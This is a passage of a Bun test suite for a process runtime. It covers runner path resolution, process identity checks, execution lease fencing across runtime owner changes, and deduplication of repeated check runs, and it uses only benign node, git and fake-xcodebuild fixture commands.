import { afterEach, describe, expect, test } from 'bun:test';
import { createHash } from 'crypto';
import {
  chmodSync,
  existsSync,
  mkdtempSync,
  mkdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';
import { spawn, spawnSync } from 'child_process';
import { executionIdentityForRepository } from '../../src/runtime/control-plane/execution/execution-identity';
import {
  __resetLiveMonitorsForTests,
  cancelProcess,
  claimProcessCheckExecution,
  claimProcessInvocation,
  claimProcessRequest,
  claimsForCheck,
  claimsForRepositoryCommand,
  fingerprintProcessCommand,
  gcOrphanedProcessRequestBindings,
  gcTerminalProcesses,
  getProcessHandle,
  getProcessRecord,
  listActiveProcessIds,
  listRecoverableProcessRecords,
  processCheckCompletionReceipt,
  processLogDir,
  reconcileAbandonedPreSpawnProcess,
  recoverManagedProcesses,
  readProcessLogs,
  runCheckViaProcessRuntime,
  spawnManagedProcess,
  processRuntimeResourceDiagnostics,
  tryCompleteProcessRecord,
  waitForCheckProcess,
  waitForProcess,
} from '../../src/runtime/execution/process-runtime';
import type { ProcessHandle } from '../../src/runtime/execution/process-runtime/types';
const sixDaysMs = 6 * 24 * 60 * 60_000;
const eightDaysMs = 8 * 24 * 60 * 60_000;
import {
  createProcessRecord,
  deleteProcessRecord,
  listProcessRecords,
  repositoryProcessesRoot,
  updateProcessRecord,
} from '../../src/runtime/execution/process-runtime/store';
import {
  resolveProcessRunnerEntryPath,
  resolveProcessRunnerInvocation,
} from '../../src/runtime/execution/process-runtime/runtime';
import {
  forgeInstanceExecutionTarget,
  gcOrphanedProcessHandleIndexEntries,
  recordProcessHandleIndexEntry,
  readProcessHandleIndexEntry,
} from '../../src/runtime/execution/process-runtime/handle-index';
import {
  readControlPlaneRecord,
  writeControlPlaneRecord,
} from '../../src/runtime/control-plane/persistence/sqlite-store';
import {
  claimRunnerStarted,
  runProcessRunnerFromDescriptor,
  type ProcessCommandDescriptor,
} from '../../src/runtime/execution/process-runtime/process-runner-entry';
import {
  classifyRepositoryCommand,
  classifyRepositoryCommandReplay,
  isSafeFixedShellCombination,
  shellCommandHasUnsafeConstructs,
} from '../../src/cli/repositories/command-classifier';
import { runCanonicalCommand } from '../../src/runtime/repositories/command-process';
import {
  classifyRepositoryCommandRoute,
  executeRepositoryCommandViaProcessRuntime,
  getRepositoryCommandProcess,
  readRepositoryCommandProcessLogs,
  waitRepositoryCommandProcess,
} from '../../src/runtime/execution/process-runtime/command-facade';
import {
  cancelAllLightweightProcesses,
  cancelLightweightProcess,
  clearLightweightProcessMemoryForTest,
  getLightweightProcessHandle,
  readLightweightProcessLogs,
  startLightweightInternalProcess,
  startLightweightRepositoryCommand,
  waitForLightweightProcess,
} from '../../src/runtime/execution/process-runtime/lightweight-managed';
import { classifyGatewayExecutionPath } from '../../adapters/mcp/runtime-gateway/router';
import {
  persistedCheckSemanticScopeKey,
  runPersistedCheckViaProcessRuntime,
} from '../../adapters/mcp/runtime-gateway/persisted-check-process';
import {
  classifyPersistedCheckTerminalEvidence,
  readPersistedCheckResultReceipt,
} from '../../src/runtime/execution/process-runtime/check-result';
import { ensureControllerHome, repositoryControllerRoot } from '../../src/effects/controller-home';
import { withControllerLock } from '../../src/effects/controller-locks';
import { registerRepository } from '../../src/runtime/repositories/registry';
import { routeExecution } from '../../src/runtime/execution/thin-harness';
import {
  listActiveLeases,
  acquireExecutionLeases,
  releaseExecutionLeases,
} from '../../src/runtime/resources/leases/store';
import { resourceClaimsConflict } from '../../src/runtime/resources/claims/conflicts';
import { acquireRuntimeOwnership } from '../../src/runtime/root/ownership';
import { ensureActiveRuntimeRelease, publishRuntimeRelease } from '../../src/runtime/root/release-store';
import {
  bindRuntimeWriteClaim,
  clearRuntimeWriteClaimForTests,
  currentRuntimeWriteClaimEnvironment,
} from '../../src/runtime/root/write-fence';
import {
  defaultProcessIdentityProbe,
  executableFingerprint,
  parseLinuxProcessStartTime,
  processIdentityMatches,
} from '../../src/runtime/shared/process-identity';
import { ensureRepositoryRuntimeStorage } from '../../src/runtime/repositories/runtime-storage';
import { resolveEphemeralWorkspaceTarget } from '../../src/runtime/repositories/ephemeral-workspace';
import { sanitizeFileComponent } from '../../src/runtime/shared/json-files';
import {
  callProcessTool,
  DEFAULT_PROCESS_WAIT_ATTACH_BUDGET_MS,
} from '../../src/runtime/execution/process-runtime/tool-dispatch';
import { processToolDefinitions } from '../../adapters/mcp/runtime-gateway/process-tools';
import type { MultiRepositoryMcpToolContext } from '../../adapters/mcp/multi-repository';
import { rebuildRepositoryProjection } from '../../src/runtime/projections/materialized-view';
import { rotateRuntimeGeneration } from '../../src/runtime/control-plane/runtime-generation';
import { iosTestEvidenceResourceId } from '../../src/runtime/control-plane/generated-cache-retention';
import { getOwnedResource } from '../../packages/kernel/identity/api/index';

const roots: string[] = [];
const FORGE_ROOT = join(import.meta.dir, '../..');

afterEach(() => {
  __resetLiveMonitorsForTests();
  clearRuntimeWriteClaimForTests();
  while (roots.length > 0) {
    try {
      rmSync(roots.pop()!, { recursive: true, force: true });
    } catch {
      /* ignore cleanup races with still-exiting children */
    }
  }
});

function runtimeManifest(
  controllerHome: string,
  releaseId: string,
  artifactIdentity: string,
  workerProtocolVersion = 1,
): string {
  const path = join(controllerHome, `${releaseId}.manifest.json`);
  writeFileSync(
    path,
    JSON.stringify({
      schemaVersion: 1,
      releaseId,
      artifactIdentity,
      entrypoint: 'forge-runtime',
      arguments: [],
      configurationSchemaVersion: 1,
      controllerHome,
      databaseSchemaCompatibility: { minimum: 1, maximum: 1 },
      workerProtocolVersion,
      createdAt: new Date().toISOString(),
    }),
  );
  return path;
}

function bindCanonicalRuntime(
  controllerHome: string,
  runtimeInstanceId = 'runtime-test',
  releaseId = 'release-test',
  artifactIdentity = 'artifact-test',
) {
  const owner = acquireRuntimeOwnership(controllerHome, runtimeInstanceId);
  const authority = ensureActiveRuntimeRelease(
    controllerHome,
    runtimeManifest(controllerHome, releaseId, artifactIdentity),
  );
  const claim = bindRuntimeWriteClaim({ controllerHome, owner: owner.record, authority });
  return { owner, authority, claim };
}

function bindTestRuntimeClaim(input: Parameters<typeof bindRuntimeWriteClaim>[0] & { fencingToken?: string }) {
  const { fencingToken, ...canonical } = input;
  return bindRuntimeWriteClaim({
    ...canonical,
    ...(fencingToken ? { releaseFencingToken: fencingToken } : {}),
  });
}

function resolveNodeExecutableForTest(): string {
  const candidates = [process.env.NODE_BIN, '/opt/homebrew/bin/node', '/usr/local/bin/node'].filter(
    (item): item is string => typeof item === 'string' && item.trim().length > 0,
  );
  for (const candidate of candidates) {
    if (existsSync(candidate)) return candidate;
  }
  const pathDirs = (process.env.PATH ?? '').split(':').filter(Boolean);
  for (const dir of pathDirs) {
    const bin = join(dir, 'node');
    if (existsSync(bin)) return bin;
  }
  return 'node';
}

const NODE_EXECUTABLE = resolveNodeExecutableForTest();

function fixture() {
  const root = mkdtempSync(join(tmpdir(), 'process-runtime-'));
  roots.push(root);
  const controllerHome = join(root, 'controller');
  const repoRoot = join(root, 'repo');
  mkdirSync(controllerHome, { recursive: true });
  mkdirSync(join(repoRoot, 'src'), { recursive: true });
  spawnSync('git', ['-C', repoRoot, 'init', '-b', 'main'], { encoding: 'utf8' });
  spawnSync('git', ['-C', repoRoot, 'config', 'user.name', 'Test'], { encoding: 'utf8' });
  spawnSync('git', ['-C', repoRoot, 'config', 'user.email', 'test@example.com'], { encoding: 'utf8' });
  writeFileSync(join(repoRoot, 'README.md'), 'process runtime fixture\n');
  writeFileSync(
    join(repoRoot, 'package.json'),
    JSON.stringify(
      {
        name: 'fixture',
        scripts: {
          'check:type': 'node -e "process.exit(0)"',
          test: 'node -e "process.exit(0)"',
        },
      },
      null,
      2,
    ),
  );
  mkdirSync(join(repoRoot, '.forge'), { recursive: true });
  writeFileSync(
    join(repoRoot, '.forge', 'checks.json'),
    JSON.stringify(
      {
        version: 1,
        checks: {
          'quick-ok': {
            description: 'instant ok',
            command: ['node', '-e', 'process.exit(0)'],
            timeoutMs: 30_000,
          },
          'quick-fail': {
            description: 'instant acceptance failure',
            command: ['node', '-e', 'process.exit(7)'],
            timeoutMs: 30_000,
          },
          'quick-sleep': {
            description: 'short sleep for managed handle',
            command: ['node', '-e', 'setTimeout(() => process.exit(0), 2500)'],
            timeoutMs: 30_000,
          },
        },
      },
      null,
      2,
    ),
  );
  spawnSync('git', ['-C', repoRoot, 'add', '.'], { encoding: 'utf8' });
  spawnSync('git', ['-C', repoRoot, 'commit', '-m', 'init'], { encoding: 'utf8' });
  ensureControllerHome(controllerHome);
  const repository = registerRepository({ path: repoRoot, controllerHome, displayName: 'process-rt' });
  return { root, controllerHome, repoRoot, repository };
}

function processBindingKey(value: unknown): string {
  return createHash('sha256').update(JSON.stringify(value)).digest('hex');
}

describe('Unified Process Runtime', () => {
  test('resolves immutable process runner from FORGE_RELEASE_PATH when execPath is the stable mirror', () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-release-path-'));
    roots.push(root);
    const releaseRoot = join(root, 'release');
    const stableRoot = join(root, 'stable');
    mkdirSync(releaseRoot, { recursive: true });
    mkdirSync(stableRoot, { recursive: true });
    const releaseRunner = join(releaseRoot, 'process-runner.js');
    const configuredRunner = join(root, 'configured-runner.js');
    writeFileSync(releaseRunner, 'release runner\n');
    writeFileSync(configuredRunner, 'configured runner\n');

    const mirroredExec = join(stableRoot, 'forge-runtime');
    expect(
      resolveProcessRunnerEntryPath(
        mirroredExec,
        {
          FORGE_RELEASE_PATH: releaseRoot,
          FORGE_CONTROLLER_RUNTIME_SOURCE_ROOT: releaseRoot,
        },
        root,
      ),
    ).toBe(releaseRunner);
    expect(
      resolveProcessRunnerEntryPath(
        mirroredExec,
        {
          FORGE_PROCESS_RUNNER_ENTRY: configuredRunner,
          FORGE_RELEASE_PATH: releaseRoot,
        },
        root,
      ),
    ).toBe(configuredRunner);
  });

  test('honors standalone-binary release authority for a .js-named compiled Process Runner', () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-invocation-mode-'));
    roots.push(root);
    const runner = join(root, 'process-runner.js');
    writeFileSync(runner, 'native-runner-placeholder');
    writeFileSync(join(root, 'manifest.json'), JSON.stringify({ executionMode: 'standalone-binary' }));

    expect(resolveProcessRunnerInvocation(runner, '/tmp/process-descriptor.json')).toEqual({
      command: runner,
      args: ['--descriptor', '/tmp/process-descriptor.json'],
    });

    rmSync(join(root, 'manifest.json'));
    const legacy = resolveProcessRunnerInvocation(runner, '/tmp/process-descriptor.json');
    expect(legacy.command).not.toBe(runner);
    expect(legacy.args).toEqual([runner, '--descriptor', '/tmp/process-descriptor.json']);
  });

  test('terminal Process Runtime registers exact literal xcodebuild result ownership under repo-harness', async () => {
    const fx = fixture();
    const runtime = bindCanonicalRuntime(fx.controllerHome);
    const fakeBin = join(fx.root, 'bin');
    const fakeXcodebuild = join(fakeBin, 'xcodebuild');
    const resultBundle = join(fx.repoRoot, '.repo-harness', 'process-runtime', 'managed.xcresult');
    mkdirSync(fakeBin, { recursive: true });
    writeFileSync(fakeXcodebuild, '#!/bin/sh\nmkdir -p "$3"\nprintf "managed evidence" > "$3/Info.plist"\n');
    chmodSync(fakeXcodebuild, 0o755);

    try {
      const handle = await spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: {
          kind: 'argv',
          executable: fakeXcodebuild,
          args: ['test', '-resultBundlePath', resultBundle],
          cwd: fx.repoRoot,
        },
        interactiveWaitMs: 5_000,
        timeoutMs: 30_000,
      });
      expect(handle.ok).toBe(true);
      expect(existsSync(resultBundle)).toBe(true);
      const resource = getOwnedResource(
        fx.controllerHome,
        iosTestEvidenceResourceId(fx.repository.repoId, resultBundle),
      );
      expect(resource).toMatchObject({
        status: 'active',
        targetRef: realpathSync(resultBundle),
        provenance: {
          creator: `forge:ios.xcode_test:process:${handle.processId}`,
          repoId: fx.repository.repoId,
        },
        retention: { intent: 'persistent_until_explicit_release' },
        cleanupCapable: true,
      });
    } finally {
      runtime.owner.release();
    }
  });

  test('repository command facade blocks inline plugin execution bypass before spawning or leasing', async () => {
    const fx = fixture();
    const runtime = bindCanonicalRuntime(fx.controllerHome);
    try {
      const beforeProcesses = listActiveProcessIds(fx.controllerHome, fx.repository.repoId);
      const beforeLeases = listActiveLeases(fx.controllerHome, fx.repository.repoId);
      const source = `import { executeBrowserPluginAction } from './src/runtime/plugins/browser-adapter'; await executeBrowserPluginAction({});`;
      await expect(
        executeRepositoryCommandViaProcessRuntime({
          controllerHome: fx.controllerHome,
          repository: fx.repository,
          command: ['bash', '-lc', `bun -e ${JSON.stringify(source)}`],
          executionIdentity: executionIdentityForRepository(fx.repository),
        }),
      ).rejects.toThrow('PLUGIN_ACTION_EXECUTION_REQUIRES_TYPED_PLUGIN_TOOL');
      expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).toEqual(beforeProcesses);
      expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toEqual(beforeLeases);

      const ordinary = await executeRepositoryCommandViaProcessRuntime({
        controllerHome: fx.controllerHome,
        repository: fx.repository,
        command: ['node', '-e', 'process.stdout.write("ordinary-eval-ok")'],
        executionIdentity: executionIdentityForRepository(fx.repository),
        timeoutMs: 10_000,
        interactiveWaitMs: 5_000,
      });
      expect(ordinary.ok).toBe(true);
      expect(ordinary.stdout).toContain('ordinary-eval-ok');
    } finally {
      runtime.owner.release();
      clearRuntimeWriteClaimForTests();
    }
  });

  test('default process identity probe reads command and start time together', () => {
    if (process.platform !== 'win32')
      expect(defaultProcessIdentityProbe.inspect?.(process.pid)).toMatchObject({
        command: expect.any(String),
        startTime: expect.any(String),
      });
  });

  test('Linux process identity uses stable /proc start ticks and keeps legacy records readable', () => {
    if (process.platform !== 'linux') return;

    const fields: string[] = Array.from({ length: 20 }, (_, index) => (index === 0 ? 'S' : '0'));
    fields[19] = '987654';
    expect(
      parseLinuxProcessStartTime(
        '42 (worker ) with spaces) ' + fields.join(' '),
        '01234567-89ab-cdef-0123-456789abcdef',
      ),
    ).toBe('linux-proc-start:01234567-89ab-cdef-0123-456789abcdef:987654');

    const inspected = defaultProcessIdentityProbe.inspect?.(process.pid);
    const command = defaultProcessIdentityProbe.command(process.pid);
    expect(inspected?.startTime).toMatch(/^linux-proc-start:[0-9a-f-]{36}:\d+$/);
    expect(command).toBe(inspected?.command);
    expect(
      processIdentityMatches(
        {
          pid: process.pid,
          processStartTime: inspected!.startTime!,
          executableFingerprint: executableFingerprint(command!),
        },
        process.pid,
      ),
    ).toEqual({ matches: true });

    const legacy = defaultProcessIdentityProbe.legacyInspect?.(process.pid);
    expect(legacy?.command && legacy.startTime).toBeTruthy();
    expect(
      processIdentityMatches(
        {
          pid: process.pid,
          processStartTime: legacy!.startTime!,
          executableFingerprint: executableFingerprint(legacy!.command!),
        },
        process.pid,
      ),
    ).toEqual({ matches: true });
  });

  test('executable fingerprint mismatch is rejected before a legacy start-time mismatch can be bridged', () => {
    if (process.platform !== 'linux') return;
    const legacy = defaultProcessIdentityProbe.legacyInspect?.(process.pid);
    expect(legacy?.command).toBeTruthy();
    expect(
      processIdentityMatches(
        {
          pid: process.pid,
          processStartTime: 'legacy-start-time-before-clock-correction',
          executableFingerprint: 'wrong-executable-fingerprint',
        },
        process.pid,
      ).reason,
    ).toBe('executable_fingerprint_changed');
  });

  test('ephemeral Process leases enforce conflicts without polluting durable projection readiness', () => {
    const fx = fixture();
    bindCanonicalRuntime(fx.controllerHome);
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const first = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      'process:ephemeral-projection-test',
      [{ resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 60_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(first.acquired).toBe(true);
    expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toHaveLength(1);

    const projection = rebuildRepositoryProjection(fx.controllerHome, fx.repository.repoId);
    expect(projection.activeLeases).toBe(0);
    expect(projection.releaseFrozen).toBe(false);

    const blocked = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      'process:ephemeral-projection-contender',
      [{ resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 60_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(blocked.acquired).toBe(false);
    expect(blocked.blockers).toContainEqual(
      expect.objectContaining({
        resourceKey,
        ownerJobId: 'process:ephemeral-projection-test',
      }),
    );
  });

  test('canonical Runtime incarnation generation is preserved in ephemeral lease ownership', () => {
    const fx = fixture();
    const runtime = bindCanonicalRuntime(fx.controllerHome, 'runtime-generation-env');
    const previousRuntimeInstance = process.env.FORGE_RUNTIME_INSTANCE_ID;
    const previousGeneration = process.env.FORGE_RUNTIME_INCARNATION_GENERATION;
    try {
      process.env.FORGE_RUNTIME_INSTANCE_ID = runtime.claim.runtimeInstanceId;
      process.env.FORGE_RUNTIME_INCARNATION_GENERATION = String(runtime.claim.fencingGeneration);
      const acquired = acquireExecutionLeases(
        fx.controllerHome,
        fx.repository.repoId,
        'plugin:generation-env-fixture',
        [{ resourceKey: 'provider-state:generation-env-fixture', mode: 'write', repoId: fx.repository.repoId }],
        {
          ttlMs: 300_000,
          visibility: 'ephemeral',
          notifyScheduler: false,
          invalidateProjection: false,
          emitRuntimeEvent: false,
        },
      );
      expect(acquired.acquired).toBe(true);
      expect(acquired.leases[0]?.ownerIdentity?.controllerInstanceId).toBe(runtime.claim.runtimeInstanceId);
      expect(acquired.leases[0]?.ownerIdentity?.controllerGeneration).toBe(String(runtime.claim.fencingGeneration));
    } finally {
      if (previousRuntimeInstance === undefined) delete process.env.FORGE_RUNTIME_INSTANCE_ID;
      else process.env.FORGE_RUNTIME_INSTANCE_ID = previousRuntimeInstance;
      if (previousGeneration === undefined) delete process.env.FORGE_RUNTIME_INCARNATION_GENERATION;
      else process.env.FORGE_RUNTIME_INCARNATION_GENERATION = previousGeneration;
      runtime.owner.release();
      clearRuntimeWriteClaimForTests();
    }
  });

  test('reclaims an ephemeral lease immediately after its canonical Runtime owner is fenced', () => {
    const fx = fixture();
    const firstRuntime = bindCanonicalRuntime(fx.controllerHome, 'runtime-before-cutover');
    const resourceKey = `provider-state:local_recovery`;
    const first = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      'plugin:release-before-cutover',
      [{ resourceKey, mode: 'write', repoId: fx.repository.repoId }],
      {
        ttlMs: 300_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
        ownerIdentity: {
          repositoryId: fx.repository.repoId,
          checkoutId: 'controller-system',
          worktreeId: 'controller-system',
          branch: 'workflow-plugin-action',
          principalId: 'test',
          controllerInstanceId: firstRuntime.claim.runtimeInstanceId,
          controllerGeneration: String(firstRuntime.claim.fencingGeneration),
        },
      },
    );
    expect(first.acquired).toBe(true);
    expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toHaveLength(1);

    const nextAuthority = publishRuntimeRelease(
      fx.controllerHome,
      runtimeManifest(fx.controllerHome, 'release-after-cutover', 'artifact-after-cutover'),
      'ephemeral-lease-cutover-test',
    );
    firstRuntime.owner.release();
    clearRuntimeWriteClaimForTests();
    const secondOwner = acquireRuntimeOwnership(fx.controllerHome, 'runtime-after-cutover');
    bindRuntimeWriteClaim({ controllerHome: fx.controllerHome, owner: secondOwner.record, authority: nextAuthority });
    const inheritedRuntimeEnvironment = currentRuntimeWriteClaimEnvironment(fx.controllerHome);
    clearRuntimeWriteClaimForTests();
    for (const [key, value] of Object.entries(inheritedRuntimeEnvironment)) process.env[key] = value;
    try {
      // Plugin actions execute in a sidecar with only inherited Runtime authority;
      // there is no pre-bound in-process write claim until the fence is checked.
      expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toHaveLength(0);
      const reacquired = acquireExecutionLeases(
        fx.controllerHome,
        fx.repository.repoId,
        'plugin:release-after-cutover',
        [{ resourceKey, mode: 'write', repoId: fx.repository.repoId }],
        {
          ttlMs: 300_000,
          visibility: 'ephemeral',
          notifyScheduler: false,
          invalidateProjection: false,
          emitRuntimeEvent: false,
        },
      );
      expect(reacquired.acquired).toBe(true);
    } finally {
      secondOwner.release();
      clearRuntimeWriteClaimForTests();
      for (const key of Object.keys(inheritedRuntimeEnvironment)) delete process.env[key];
    }
  });

  test('keeps durable leases fenced across a canonical Runtime owner change', () => {
    const fx = fixture();
    const firstRuntime = bindCanonicalRuntime(fx.controllerHome, 'runtime-durable-before-cutover');
    const resourceKey = `provider-state:durable-fixture`;
    const first = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      'durable:before-cutover',
      [{ resourceKey, mode: 'write', repoId: fx.repository.repoId }],
      {
        ttlMs: 300_000,
        ownerIdentity: {
          repositoryId: fx.repository.repoId,
          checkoutId: 'controller-system',
          worktreeId: 'controller-system',
          branch: 'workflow-plugin-action',
          principalId: 'test',
          controllerInstanceId: firstRuntime.claim.runtimeInstanceId,
          controllerGeneration: String(firstRuntime.claim.fencingGeneration),
        },
      },
    );
    expect(first.acquired).toBe(true);

    const nextAuthority = publishRuntimeRelease(
      fx.controllerHome,
      runtimeManifest(fx.controllerHome, 'release-durable-after-cutover', 'artifact-durable-after-cutover'),
      'durable-lease-cutover-test',
    );
    firstRuntime.owner.release();
    clearRuntimeWriteClaimForTests();
    const secondOwner = acquireRuntimeOwnership(fx.controllerHome, 'runtime-durable-after-cutover');
    bindRuntimeWriteClaim({ controllerHome: fx.controllerHome, owner: secondOwner.record, authority: nextAuthority });
    try {
      const blocked = acquireExecutionLeases(
        fx.controllerHome,
        fx.repository.repoId,
        'durable:after-cutover',
        [{ resourceKey, mode: 'write', repoId: fx.repository.repoId }],
        { ttlMs: 300_000 },
      );
      expect(blocked.acquired).toBe(false);
      expect(blocked.blockers).toContainEqual(
        expect.objectContaining({ ownerJobId: 'durable:before-cutover', resourceKey }),
      );
    } finally {
      secondOwner.release();
      clearRuntimeWriteClaimForTests();
    }
  });

  test('short command returns completed direct handle without re-exec', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("ok"); process.exit(0)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 15_000,
    });
    expect(handle.completed).toBe(true);
    expect(handle.ok).toBe(true);
    expect(handle.stdout).toContain('ok');
    expect(handle.durableSideEffects.executionJobCount).toBe(0);
    expect(handle.durableSideEffects.localJobCount).toBe(0);
    expect(handle.durableSideEffects.workerSpawnCount).toBe(0);
  });

  test('semantic Check identity single-flights different requests and reuses successful terminal Process evidence', async () => {
    const fx = fixture();
    const marker = join(fx.root, 'semantic-runs.txt');
    const checkExecution = {
      schemaVersion: 1 as const,
      checkId: 'semantic-check',
      cacheKey: 'cache-semantic-check',
      revision: 'revision-a',
      definitionDigest: 'definition-a',
      environmentFingerprint: 'environment-a',
      timeoutMs: 15_000,
      reuseScope: 'checkout' as const,
      scopeKey: `checkout:${fx.repository.activeCheckoutId}`,
    };
    const run = (requestId: string) =>
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: {
          kind: 'argv',
          executable: 'node',
          args: [
            '-e',
            `require('fs').appendFileSync(${JSON.stringify(marker)}, 'x'); setTimeout(() => process.exit(0), 150)`,
          ],
          cwd: fx.repoRoot,
        },
        interactiveWaitMs: 2_000,
        timeoutMs: 15_000,
        checkExecution,
        origin: { surface: 'check', checkId: 'semantic-check', requestId },
      });

    const [first, second] = await Promise.all([run('semantic-request-a'), run('semantic-request-b')]);
    expect(second.processId).toBe(first.processId);
    expect(first.semanticDeduplicated === true || second.semanticDeduplicated === true).toBe(true);
    expect(readFileSync(marker, 'utf8')).toBe('x');

    const completedReuse = await run('semantic-request-c');
    expect(completedReuse.processId).toBe(first.processId);
    expect(completedReuse.semanticDeduplicated).toBe(true);
    expect(readFileSync(marker, 'utf8')).toBe('x');
  });

  test('failed semantic Check Process is reclaimed by a new request instead of cached', async () => {
    const fx = fixture();
    const checkExecution = {
      schemaVersion: 1 as const,
      checkId: 'semantic-fail',
      cacheKey: 'cache-semantic-fail',
      revision: 'revision-fail',
      definitionDigest: 'definition-fail',
      environmentFingerprint: 'environment-fail',
      timeoutMs: 15_000,
      reuseScope: 'checkout' as const,
      scopeKey: `checkout:${fx.repository.activeCheckoutId}`,
    };
    const run = (requestId: string) =>
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(7)'], cwd: fx.repoRoot },
        interactiveWaitMs: 2_000,
        timeoutMs: 15_000,
        checkExecution,
        origin: { surface: 'check', checkId: 'semantic-fail', requestId },
      });
    const first = await run('semantic-fail-a');
    const second = await run('semantic-fail-b');
    expect(first.ok).toBe(false);
    expect(second.ok).toBe(false);
    expect(second.processId).not.toBe(first.processId);
  });

  test('consumer receipt can rebind repository-scoped semantic Process evidence but rejects identity drift', () => {
    const fx = fixture();
    const processId = 'proc_shared_receipt';
    const record = createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: 'checkout-source',
      commandId: 'command-source',
      controllerHome: fx.controllerHome,
      status: 'succeeded',
      route: 'direct',
      command: { kind: 'argv', executable: 'node', args: ['--version'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 100,
      timeoutMs: 15_000,
      maxOutputBytes: 4096,
      startedAt: '2026-08-07T00:00:00.000Z',
      updatedAt: '2026-08-07T00:00:01.000Z',
      finishedAt: '2026-08-07T00:00:01.000Z',
      exitCode: 0,
      terminalFenceToken: 1,
      terminalWritten: true,
      checkExecution: {
        schemaVersion: 1,
        checkId: 'shared-check',
        cacheKey: 'cache-shared',
        revision: 'revision-shared',
        definitionDigest: 'definition-shared',
        environmentFingerprint: 'environment-shared',
        timeoutMs: 15_000,
        reuseScope: 'repository',
        scopeKey: 'repository',
      },
      origin: {
        surface: 'check',
        checkId: 'shared-check',
        requestId: 'source-request',
        executionSessionId: 'source-session',
      },
    });
    const shared = processCheckCompletionReceipt(record, {
      repoId: fx.repository.repoId,
      checkoutId: 'checkout-consumer',
      executionSessionId: 'consumer-session',
      checkId: 'shared-check',
      requestId: 'consumer-request',
      processId,
      checkExecution: {
        cacheKey: 'cache-shared',
        revision: 'revision-shared',
        definitionDigest: 'definition-shared',
        environmentFingerprint: 'environment-shared',
        timeoutMs: 15_000,
        scopeKey: 'repository',
      },
    });
    expect(shared).toMatchObject({
      checkoutId: 'checkout-consumer',
      sourceCheckoutId: 'checkout-source',
      executionSessionId: 'consumer-session',
      requestId: 'consumer-request',
      processId,
      reusedExecution: true,
      checkCacheKey: 'cache-shared',
    });
    expect(() =>
      processCheckCompletionReceipt(record, {
        repoId: fx.repository.repoId,
        checkoutId: 'checkout-consumer',
        checkId: 'shared-check',
        processId,
        checkExecution: {
          cacheKey: 'cache-drifted',
          revision: 'revision-shared',
          definitionDigest: 'definition-shared',
          environmentFingerprint: 'environment-shared',
          timeoutMs: 15_000,
          scopeKey: 'repository',
        },
      }),
    ).toThrow(/PROCESS_CHECK_RECEIPT_IDENTITY_MISMATCH/);
  });

  test('semantic binding key crosses checkout only when the caller deliberately uses repository scope', () => {
    const fx = fixture();
    const processId = 'proc-cross-checkout';
    const source = claimProcessCheckExecution({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      sourceCheckoutId: 'checkout-a',
      scopeKey: 'repository',
      cacheKey: 'cache-cross-checkout',
      processId,
    });
    expect(source.status).toBe('claimed');
    const bindingKey = processBindingKey({
      repoId: fx.repository.repoId,
      scopeKey: 'repository',
      cacheKey: 'cache-cross-checkout',
    });
    const claimedRevision = readControlPlaneRecord(
      fx.controllerHome,
      'process_check_execution_binding',
      fx.repository.repoId,
      bindingKey,
    )?.revision;
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: 'checkout-a',
      controllerHome: fx.controllerHome,
      status: 'succeeded',
      route: 'direct',
      command: { kind: 'argv', executable: 'node', args: ['--version'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 100,
      timeoutMs: 15_000,
      maxOutputBytes: 4096,
      startedAt: '2026-08-07T00:00:00.000Z',
      updatedAt: '2026-08-07T00:00:01.000Z',
      finishedAt: '2026-08-07T00:00:01.000Z',
      exitCode: 0,
      terminalFenceToken: 1,
      terminalWritten: true,
      origin: { surface: 'check', checkId: 'cross-checkout' },
    });
    const sameSemantic = claimProcessCheckExecution({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      sourceCheckoutId: 'checkout-b',
      scopeKey: 'repository',
      cacheKey: 'cache-cross-checkout',
      processId: 'proc-other',
    });
    expect(sameSemantic.status).toBe('existing');
    expect(sameSemantic.binding.processId).toBe(processId);
